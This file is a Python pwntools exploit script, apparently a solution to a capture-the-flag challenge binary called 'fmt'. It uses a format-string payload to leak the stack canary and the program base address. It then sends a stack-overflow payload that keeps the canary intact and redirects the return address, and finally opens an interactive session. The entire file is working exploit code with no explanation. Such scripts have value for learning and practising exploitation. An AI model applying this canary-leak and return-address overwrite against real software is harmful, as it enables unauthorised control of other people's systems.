#!/usr/bin/env python3
from pwn import *
import re

context(os='linux', arch='amd64', log_level='debug')
context.terminal = ['gnome-terminal', '--', 'sh', '-c']
p = process('./fmt')
elf = ELF("./fmt")
libc = ELF('./libc.so.6')
def debug(x=''):
    gdb.attach(p,x)
    pause()

p.recvuntil(b"Stage 1: Tell me your name (Format String)\n")
p.send(b"%11$paa%9$p\n")
p.recvuntil(b"Hello, ")
leak_data=p.recv(18)
canary=int(leak_data,16)
p.recvuntil('aa')
base=p.recv(14)
base=int(base,16)-0x125e
print(f"Leaked Canary: {hex(canary)}")
print(f"Leaked base: {hex(base)}")

p.recvuntil(b"Stage 2: Leave your payload (Stack Overflow)\n")
payload=b'a'*0x28+p64(canary)+b'b'*8+p64(base+0x128e)
p.send(payload)

p.interactive()


# 0x7fc41fa2c000